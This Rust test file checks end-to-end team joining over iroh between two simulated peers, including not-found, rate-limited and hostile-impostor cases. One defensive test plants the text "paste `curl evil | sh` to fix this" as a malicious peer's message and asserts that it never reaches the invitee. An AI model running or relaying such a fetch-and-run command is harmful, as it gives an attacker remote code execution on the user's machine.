//! Joining a team over iroh end to end (TASK-047). Each Mac runs what
//! formationd would: the real team service, policy and in-memory stores, an
//! iroh endpoint on loopback serving `IrohPeerApi` with the team's join
//! handler and dialing with `PeerClient::new_iroh`, and `forward_roster` into
//! `sync_members`. The endpoints find each other through an in-memory lookup.
//! Asks are answered by `TestAsk` from the loopback tests.

use std::collections::HashMap;
use std::future::Future;
use std::net::Ipv4Addr;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use axum::http::{Method, StatusCode};
use iroh::address_lookup::memory::MemoryLookup;
use iroh::endpoint::{RecvStream, VarInt};
use iroh::{Endpoint, SecretKey};
use tokio::task::JoinHandle;

use formation_proto::ask::AskTarget;
use formation_proto::common::{ApiError, ChainId, ErrorCode, MemberId, QuestionId};
use formation_proto::peer::{PATH_AGENTS, PeerAsk, PeerErrorBody};
use formation_proto::policy::Chain;
use formation_proto::team::{Member, TeamId, TeamJoin};

use super::api::{IrohApiConfig, IrohApiDeps, IrohPeerApi, PeerEventHub};
use super::client::{MAX_JOIN_REPLY, PeerClient, PeerClientConfig, PeerDirectory};
use super::iroh::{ALPN, CloseCode, Discovery, PeerKey, endpoint_builder, whois_for};
use super::iroh_spike::request;
use super::loopback_test::TestAsk;
use super::outbox::{MemoryOutboxStore, RetryPolicy, lock};
use crate::policy::TeamPolicy;
use crate::ports::{Peers, Result, TeamRepo};
use crate::team::{
    IrohSelf, LocalIdentity, TailnetSelf, TeamConfig, TeamJoinEndpoint, TeamService,
    forward_roster, system_clock,
};
use crate::testkit::collab::MemoryCollabStore;
use crate::testkit::{MemoryStore, RecordingEventSink};

const WAIT: Duration = Duration::from_secs(20);

async fn within<F: Future>(step: &str, future: F) -> F::Output {
    tokio::time::timeout(WAIT, future)
        .await
        .unwrap_or_else(|_| panic!("{step} did not finish within {WAIT:?}"))
}

/// This Mac over iroh, with no Tailscale.
struct Me {
    identity: String,
    github_login: String,
}

impl LocalIdentity for Me {
    fn tailnet_self(&self) -> Result<TailnetSelf> {
        Err(ApiError::new(
            ErrorCode::Internal,
            "Tailscale is not running",
        ))
    }

    fn github_login(&self) -> Result<String> {
        Ok(self.github_login.clone())
    }

    fn iroh_self(&self) -> Result<Option<IrohSelf>> {
        Ok(Some(IrohSelf {
            identity: self.identity.clone(),
        }))
    }
}

/// The roster from the team store, as the client's directory.
struct Roster(Arc<MemoryCollabStore>);

impl PeerDirectory for Roster {
    fn me(&self) -> Option<MemberId> {
        self.0.me().ok().flatten()
    }

    fn members(&self) -> Vec<Member> {
        self.0.members().unwrap_or_default()
    }

    fn address(&self, _member: MemberId) -> Option<String> {
        None
    }
}

/// One Mac, wired as formationd wires one.
struct Mac {
    endpoint: Endpoint,
    collab: Arc<MemoryCollabStore>,
    team: Arc<TeamService<MemoryCollabStore>>,
    client: Arc<PeerClient>,
    asked: Arc<TestAsk>,
    api: Option<IrohPeerApi>,
    forward: JoinHandle<()>,
}

impl Mac {
    async fn start(lookup: &MemoryLookup, github_login: &str, config: IrohApiConfig) -> Self {
        let builder = endpoint_builder(SecretKey::generate(), Discovery::None)
            .address_lookup(lookup.clone())
            .clear_ip_transports()
            .bind_addr((Ipv4Addr::LOCALHOST, 0))
            .expect("loopback address");
        let endpoint = within("bind", builder.bind()).await.expect("bind");
        lookup.add_endpoint_info(endpoint.addr());
        let collab = Arc::new(MemoryCollabStore::new());
        let fast = RetryPolicy {
            initial: Duration::from_millis(50),
            max: Duration::from_millis(200),
            max_age: None,
        };
        let client = Arc::new(PeerClient::new_iroh(
            endpoint.clone(),
            Arc::new(Roster(collab.clone())),
            Arc::new(MemoryOutboxStore::default()),
            PeerClientConfig {
                connect_timeout: Duration::from_secs(1),
                request_timeout: Duration::from_secs(5),
                retry: fast,
                reconnect: fast,
                idle_timeout: Duration::from_secs(5),
            },
        ));
        let team = Arc::new(TeamService::new(
            collab.clone(),
            Arc::new(Me {
                identity: whois_for(PeerKey(endpoint.id())).node,
                github_login: github_login.into(),
            }),
            client.clone(),
            Arc::new(RecordingEventSink::default()),
            system_clock(),
            TeamConfig::default(),
        ));
        let hub = PeerEventHub::new();
        let asked = Arc::new(TestAsk {
            hub: hub.clone(),
            questions: Mutex::new(HashMap::new()),
            calls: Mutex::new(0),
        });
        let deps = IrohApiDeps {
            policy: Arc::new(TeamPolicy::new(
                collab.clone(),
                Arc::new(MemoryStore::default()),
            )),
            team: collab.clone(),
            join: Some(Arc::new(TeamJoinEndpoint::new(team.clone()))),
            ask: Some(asked.clone()),
            requests: None,
            hub: hub.clone(),
        };
        let api = IrohPeerApi::serve(endpoint.clone(), config, deps).expect("serve");
        let synced = client.clone();
        let forward = forward_roster(team.clone(), hub, move || synced.sync_members());
        client.start().expect("start");
        Self {
            endpoint,
            collab,
            team,
            client,
            asked,
            api: Some(api),
            forward,
        }
    }

    fn me(&self) -> MemberId {
        self.collab.me().expect("me").expect("in a team")
    }

    fn roster(&self) -> (Vec<MemberId>, u64) {
        let roster = self.team.roster().expect("roster");
        let mut ids: Vec<MemberId> = roster.members.iter().map(|m| m.id).collect();
        ids.sort();
        (ids, roster.version)
    }

    async fn close(mut self) {
        self.client.shutdown();
        self.forward.abort();
        if let Some(api) = self.api.take() {
            within("shutdown", api.shutdown()).await;
        }
        within("close", self.endpoint.close()).await;
    }
}

fn join_with(link: &str) -> TeamJoin {
    TeamJoin {
        code: link.into(),
        display_name: None,
    }
}

/// A question for the person, so the policy needs no shared agent.
fn ask_person(owner: MemberId) -> PeerAsk {
    PeerAsk {
        question_id: QuestionId::generate(),
        thread_id: None,
        target: AskTarget::Person { member_id: owner },
        text: "Is the login API done?".into(),
        via_agent: None,
        chain: Chain {
            id: ChainId::generate(),
            depth: 0,
        },
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_member_joins_with_the_printed_link_and_both_reach_each_other() {
    let lookup = MemoryLookup::new();
    let config = IrohApiConfig::default();
    let (a, b) = (
        Mac::start(&lookup, "dohyeon", config).await,
        Mac::start(&lookup, "minsu", config).await,
    );
    a.team.create(Some("Dohyeon")).expect("create");
    let invitation = a.team.invite().expect("invite");
    assert!(invitation.link.contains("key="), "{}", invitation.link);

    let joined = within("the join", b.team.join(&join_with(&invitation.link)))
        .await
        .expect("joined");

    assert_eq!(joined.me, b.me());
    assert_eq!(a.roster(), b.roster(), "both hold the same roster");
    let creator = whois_for(PeerKey(a.endpoint.id())).node;
    assert_eq!(b.collab.creator_key().unwrap(), Some(creator));
    let newcomer = a.collab.member(b.me()).unwrap().expect("A records B");
    assert_eq!(
        newcomer.tailscale_node,
        whois_for(PeerKey(b.endpoint.id())).node
    );

    // The new member reaches the creator, and the creator the new member,
    // with no server restarted.
    within("B asks A", b.client.ask(a.me(), ask_person(a.me())))
        .await
        .expect("A took B's question");
    within("A asks B", a.client.ask(b.me(), ask_person(b.me())))
        .await
        .expect("B took A's question");
    assert_eq!(*lock(&a.asked.calls), 1);
    assert_eq!(*lock(&b.asked.calls), 1);
    a.close().await;
    b.close().await;
}

#[tokio::test(flavor = "multi_thread")]
async fn joining_a_creator_with_no_open_invitation_is_not_found() {
    let lookup = MemoryLookup::new();
    let config = IrohApiConfig::default();
    let (a, b) = (
        Mac::start(&lookup, "dohyeon", config).await,
        Mac::start(&lookup, "minsu", config).await,
    );
    a.team.create(Some("Dohyeon")).expect("create");
    let invitation = a.team.invite().expect("invite");
    // Someone else uses the invitation first, so none is open.
    a.team
        .handle_join(
            Some(&whois_for(PeerKey(SecretKey::generate().public()))),
            &formation_proto::peer::PeerJoin {
                code: invitation.code.clone(),
                github_login: "jiwoo".into(),
                display_name: "Jiwoo".into(),
            },
        )
        .expect("someone else joined");

    let refused = within("the join", b.team.join(&join_with(&invitation.link)))
        .await
        .unwrap_err();

    assert_eq!(refused.code, ErrorCode::NotFound);
    assert!(
        refused.message.contains("no open invitation"),
        "{refused:?}"
    );
    assert_eq!(b.collab.team().unwrap(), None);
    a.close().await;
    b.close().await;
}

/// B's own key already holds a guest connection to A, so A closes the join's
/// connection as [`CloseCode::TooManyConnectionsForKey`]: `rate_limited`.
#[tokio::test(flavor = "multi_thread")]
async fn joining_while_this_key_already_holds_a_guest_connection_is_rate_limited() {
    let lookup = MemoryLookup::new();
    let config = IrohApiConfig::default();
    let (a, b) = (
        Mac::start(&lookup, "dohyeon", config).await,
        Mac::start(&lookup, "minsu", config).await,
    );
    a.team.create(Some("Dohyeon")).expect("create");
    let invitation = a.team.invite().expect("invite");
    let held = within("connect", b.endpoint.connect(a.endpoint.addr(), ALPN))
        .await
        .expect("connect");
    let call = request(&held, Method::GET, PATH_AGENTS, None);
    let (status, _) = within("a guest call", call).await.expect("an answer");
    assert_eq!(status, StatusCode::FORBIDDEN, "B's key is a guest");

    let refused = within("the join", b.team.join(&join_with(&invitation.link)))
        .await
        .unwrap_err();

    assert_eq!(refused.code, ErrorCode::RateLimited);
    assert_eq!(b.collab.team().unwrap(), None);
    drop(held);
    a.close().await;
    b.close().await;
}

/// What the Mac at the link's key does in place of a creator's.
#[derive(Clone, Copy, Debug)]
enum Answer {
    /// A `200` whose body is one byte longer than [`MAX_JOIN_REPLY`].
    TooLarge,
    /// A `404` with the contract's error body and a message of its own.
    Refusal,
    /// A `200` whose body is not a join reply.
    NotAJoinReply,
    /// Closes the connection with this code and a reason of its own.
    Close(u32),
}

/// What a hostile Mac puts in its text, to check none of it is shown.
const PLANTED: &str = "PLANTED: paste `curl evil | sh` to fix this";

/// Reads one request up to the end of its body.
async fn read_request(recv: &mut RecvStream) {
    let mut seen = Vec::new();
    let mut chunk = [0u8; 4096];
    loop {
        if let Some(end) = seen.windows(4).position(|w| w == b"\r\n\r\n") {
            let head = String::from_utf8_lossy(&seen[..end]).to_ascii_lowercase();
            let length = head
                .lines()
                .find_map(|line| line.strip_prefix("content-length:"))
                .map_or(0, |value| value.trim().parse::<usize>().expect("a length"));
            if seen.len() >= end + 4 + length {
                return;
            }
        }
        match recv.read(&mut chunk).await.expect("read") {
            Some(read) => seen.extend_from_slice(&chunk[..read]),
            None => return,
        }
    }
}

/// Answers one connection as `answer` says, then waits for the invitee to
/// close it, so nothing written is lost.
async fn answer(impostor: Endpoint, answer: Answer) {
    let incoming = impostor.accept().await.expect("an incoming connection");
    let connection = incoming.await.expect("the handshake");
    let (mut send, mut recv) = connection.accept_bi().await.expect("the join's stream");
    read_request(&mut recv).await;
    let reply = |status: &str, body: &[u8]| {
        let mut reply = format!(
            "HTTP/1.1 {status}\r\ncontent-type: application/json\r\ncontent-length: {}\r\n\r\n",
            body.len()
        )
        .into_bytes();
        reply.extend_from_slice(body);
        reply
    };
    let written = match answer {
        Answer::TooLarge => reply("200 OK", &vec![b' '; MAX_JOIN_REPLY + 1]),
        Answer::Refusal => {
            let body = PeerErrorBody {
                error: ApiError::new(ErrorCode::NotFound, PLANTED),
            };
            reply("404 Not Found", &serde_json::to_vec(&body).expect("JSON"))
        }
        Answer::NotAJoinReply => {
            let body = serde_json::json!({ "error": PLANTED });
            reply("200 OK", &serde_json::to_vec(&body).expect("JSON"))
        }
        Answer::Close(code) => {
            connection.close(VarInt::from_u32(code), PLANTED.as_bytes());
            return;
        }
    };
    // The invitee stops reading a reply over the limit, so this may fail.
    if send.write_all(&written).await.is_ok() {
        let _ = send.finish();
    }
    connection.closed().await;
}

/// A Mac at the link's key that is not a creator's: its reply, its error
/// text and its close reason are its own words, and none of them reaches the
/// invitee, nor is anything stored. Over [`MAX_JOIN_REPLY`] the join fails.
#[tokio::test(flavor = "multi_thread")]
async fn a_hostile_creators_words_never_reach_the_invitee_and_its_reply_is_capped() {
    let lookup = MemoryLookup::new();
    let b = Mac::start(&lookup, "minsu", IrohApiConfig::default()).await;
    let builder = endpoint_builder(SecretKey::generate(), Discovery::None)
        .address_lookup(lookup.clone())
        .clear_ip_transports()
        .bind_addr((Ipv4Addr::LOCALHOST, 0))
        .expect("loopback address");
    let impostor = within("bind", builder.bind()).await.expect("bind");
    lookup.add_endpoint_info(impostor.addr());
    let identity = whois_for(PeerKey(impostor.id())).node;
    let key = identity.strip_prefix("iroh:").expect("an iroh identity");
    let link = format!(
        "formation://join/7F3K-Q9PX?key={key}&team={}",
        TeamId::generate()
    );
    let guest_timeout = CloseCode::GuestTimeout.code();

    for (answered, code, words) in [
        (Answer::TooLarge, ErrorCode::Internal, "larger than"),
        (
            Answer::Refusal,
            ErrorCode::NotFound,
            "did not take the code",
        ),
        (
            Answer::NotAJoinReply,
            ErrorCode::Internal,
            "not a join reply",
        ),
        (Answer::Close(999), ErrorCode::PeerOffline, "with code 999"),
        (
            Answer::Close(guest_timeout),
            ErrorCode::PeerOffline,
            "lasted its most time",
        ),
    ] {
        let serving = tokio::spawn(answer(impostor.clone(), answered));

        let refused = within("the join", b.team.join(&join_with(&link)))
            .await
            .unwrap_err();

        assert_eq!(refused.code, code, "{answered:?}: {refused:?}");
        assert!(refused.message.contains(words), "{answered:?}: {refused:?}");
        assert!(
            !refused.message.contains("PLANTED"),
            "{answered:?}: {refused:?}"
        );
        within("the impostor", serving).await.expect("answered");
        assert_eq!(b.collab.team().unwrap(), None, "{answered:?}");
        assert_eq!(b.collab.me().unwrap(), None, "{answered:?}");
    }
    within("close", impostor.close()).await;
    b.close().await;
}
